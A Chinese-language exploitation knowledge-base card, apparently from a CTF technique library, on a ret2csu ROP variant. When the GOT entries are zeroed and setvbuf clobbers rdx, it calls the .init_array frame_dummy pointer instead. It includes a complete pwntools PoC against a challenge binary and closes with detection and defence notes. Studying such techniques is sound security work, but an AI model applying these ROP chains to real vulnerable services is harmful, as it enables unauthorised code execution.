---
id: binary-pwn-rop-ret2csu-call-target-init-array-frame-dummy-rdx-preserve
title: ret2csu 的 call 目标来源选择：GOT 项被清零 / setvbuf 会把 rdx 改成 0xffffffff 时，改调 .init_array 的 frame_dummy 指针让 rdx 保持 0xdeadcafebabebeef
type: scenario
domain: binary
path: binary/pwn/rop
technique: ret2csu-call-target-init-array-rdx-preserve
tags:
- pwn
- rop
- x64
- ret2csu
- libc-csu-init
- got
- init-array
- frame-dummy
- stack-overflow
cve: []
severity: medium
confidence: high
status: verified
created: '2026-12-17'
updated: '2026-12-17'
verification:
  verified_by: V1360
  verified_at: '2026-12-17T13:07:45+08:00'
  notes: 已对照原文源码/脚本与全部 9 张截图核对：pwnme 清零 0x601018/28/30/38、GOT(tel 0x601000) 0x601020=system@plt+6 与 0x601040=setvbuf、setvbuf+266 add rsp,8 / +270 mov edx,0xffffffff、0x400880/0x400896 两段 gadget、0x600e10(__init_array_start)->0x4006d0(frame_dummy)、win 0x4007b1 与 payload 布局均与原文一致；无版本标记（原文未写）正确；dedup new 与 ret2csu-write-got-leak/ret2dlresolve 两卡场景不同；无 URL/来源/题名。
url: /docs/binary/pwn/rop/binary-pwn-rop-ret2csu-call-target-init-array-frame-dummy-rdx-preserve/
draft: false
kb_aliases:
- ret2csu GOT 被清零
- ret2csu setvbuf 改 rdx
- ret2csu init_array frame_dummy
- ret2csu 保留 rdx 的 call 目标
- __init_array_start 0x600e10
- 万能 gadget call 目标选择
---

## 一句话结论

ret2csu 的 `call qword ptr [r12+rbx*8]` 需要一个「内存里存着可调用函数指针」的来源：常规用 GOT，但若目标在溢出前把多个 GOT 项清零（如 pwnme 里把 puts/printf/memset/fgets 的 GOT 写 0），剩下的 libc 函数又可能带副作用改写寄存器（setvbuf 内有 `mov edx, 0xffffffff`），把三参调用要保留的 rdx 破坏——此时可把 r12 换成 `.init_array` 的函数指针（`0x600e10` → `frame_dummy` 0x4006d0）：它只做初始化就返回、不碰 rdx，于是 `rdx=0xdeadcafebabebeef` 能原样传给后门函数。

## 原理

- 万能 gadget（`__libc_csu_init` 两段，本例映射）：pop6 段 0x400896 `add rsp, 8; pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret`；中段 0x400880 `mov rdx, r15; mov rsi, r14; mov edi, r13d; call qword ptr [r12+rbx*8]`，随后 `add rbx, 1; cmp rbp, rbx; jnz 0x400880`。设 rbx=0、rbp=1 → 只调一次后进入尾部 pop6。
- `call qword ptr [r12+rbx*8]` 会解引用 r12 指向的内存当函数地址：r12 必须是「存有函数指针的地址」。常规做法是 GOT 表项（已解析的 GOT 项=libc 真地址）。
- 本例 pwnme 在 `fgets` 前用 `mov qword ptr [rax], 0` 把 GOT 中的 puts(0x601018)/printf(0x601028)/memset(0x601030)/fgets(0x601038) 清零 → 这些 GOT 项读出 0，`call [r12]` 直接崩（原文先用 0x601018 试，gdb 报无效地址且为 0）。
- 剩下的已解析 GOT 项只有 setvbuf(0x601040)（system@got 0x601020 未解析，仍指向 system@plt+6）。但跟踪发现执行到 `<setvbuf+266>` 是 `add rsp, 8; mov edx, 0xffffffff`（原文截图）——rdx 被改成 0xffffffff，后门函数要求的第三参 `0xdeadcafebabebeef` 被破坏，ret2win 无法成功。
- 改从其它「内存里放函数指针」的地址找：`0x600e10` 是 `.init_array`（`__init_array_start`），内容是 `0x4006d0`（frame_dummy）。r12=0x600e10 时 `call [r12]` 实际调用 `frame_dummy`——C 运行时初始化函数，做完 `push rbp; ...` 就返回，不动 rdx（也不动 rsi/rdi）→ rdx 保持 `0xdeadcafebabebeef`，返回后走尾部 pop6 再 ret 到后门函数 0x4007b1。
- 为什么可行：`call [r12+rbx*8]` 只要求目标函数能正常返回且不破坏需要保留的参数寄存器；`.init_array`/`.fini_array` 等静态段里的初始化函数指针就是随时可用的替代来源。

## 触发条件

- x64 Linux ELF 栈溢出入口；存在 `__libc_csu_init` 万能 gadget（或等价 pop6 + mov rdx/rsi/edi + call [r12+rbx*8] 序列）；
- 需要三参调用（rdx 为关键参数）但程序没有 `pop rdx` 等直接 gadget；
- GOT 中可用的目标被清零（或能调用的 libc 函数带副作用改 rdx）；
- 二进制里能找到未被破坏的「函数指针」内存地址（.init_array/.fini_array 等）。

## 利用步骤

1. 反汇编确认 csu 两段 gadget 与寄存器映射（本例 0x400896 的 `add rsp,8; pop rbx; pop rbp; pop r12; pop r13; pop r14; pop r15; ret`，0x400880 的 `mov rdx, r15; mov rsi, r14; mov edi, r13d; call [r12+rbx*8]`）。
2. 看 GOT：若目标 GOT 项被清零（gdb `tel 0x601000` 看到 0x601018/28/30/38 为 0），不能用；可用项若会改 rdx（setvbuf 的 `mov edx, 0xffffffff`），也不能用。
3. 找替代函数指针：如 `tel 0x600e10` → `0x600e10 (__init_array_start) -> 0x4006d0 (frame_dummy)`；选会 return 且不改 rdx 的（frame_dummy）。
4. 构造链：溢出 0x20 缓冲 → 保存 rbp → 0x400896（add rsp,8 的 padding）→ rbx=0、rbp=1、r12=0x600e10、r13=0x601060、r14=0、r15=0xdeadcafebabebeef → 0x400880 →（尾部 add rsp,8 + 6 个 pop 填充）→ 后门函数 0x4007b1。
5. 发 payload 拿 shell/flag。

## PoC

```python
from pwn import *
context.arch = 'amd64'
cn = process('./chall')
init_add = 0x0600E10   # __init_array_start -> 0x4006d0 frame_dummy
rop1_add = 0x0400896   # add rsp, 8 ; pop rbx ; pop rbp ; pop r12 ; pop r13 ; pop r14 ; pop r15 ; ret
rop2_add = 0x0400880   # mov rdx, r15 ; mov rsi, r14 ; mov edi, r13d ; call qword ptr [r12+rbx*8]
win_add  = 0x04007B1
cn.recvuntil('beef')
payload  = 'A'*0x20
payload += p64(0)                    # saved rbp
payload += p64(rop1_add)             # ret
payload += p64(0)                    # add rsp,8 padding
payload += p64(0)                    # rbx
payload += p64(1)                    # rbp（rbx+1 == rbp，只循环一次）
payload += p64(init_add)             # r12 -> call [r12]
payload += p64(0x0601060)            # r13 -> edi
payload += p64(0)                    # r14 -> rsi
payload += p64(0xdeadcafebabebeef)   # r15 -> rdx
payload += p64(rop2_add)             # ret
payload += p64(0)                    # add rsp,8 padding
payload += p64(0)*6                  # pop rbx, rbp, r12, r13, r14, r15
payload += p64(win_add)              # ret
cn.sendline(payload)
cn.interactive()
```

## 变体与关联

- 万能 gadget 原理与错位隐藏 gadget（pop rdi;ret 等）：`binary-pwn-rop-x64-csu-hidden-pop-rdi-rsi-gadgets`。
- ret2csu 泄 GOT 的经典用法：`binary-pwn-rop-ret2csu-write-got-leak-ret2libc`。
- .fini_array 函数指针 hijack：`binary-pwn-fini-array-hijack-bss-shellcode`。
- GOT 覆写 + ret2csu：`binary-pwn-rop-got-overwrite-mprotect-ret2csu-bss-shellcode`。
- 其他架构 ret2csu：aarch64/arm32/mips 系列卡（如 `binary-pwn-rop-aarch64-ret2csu-register-mapping-ret2libc`）。

## 检测与防御

- 检测：ROP 链出现 `pop rbx..pop r15` 六连 pop + `call [r12+rbx*8]` 模式，且 r12 指向 .init_array/.fini_array 等非 GOT 指针表。
- 防御：Full RELRO + PIE + canary；strip/改编译器减少 csu 序列；GOT 清零式防护只能拖延，不能依赖；启用 CET/IBT。
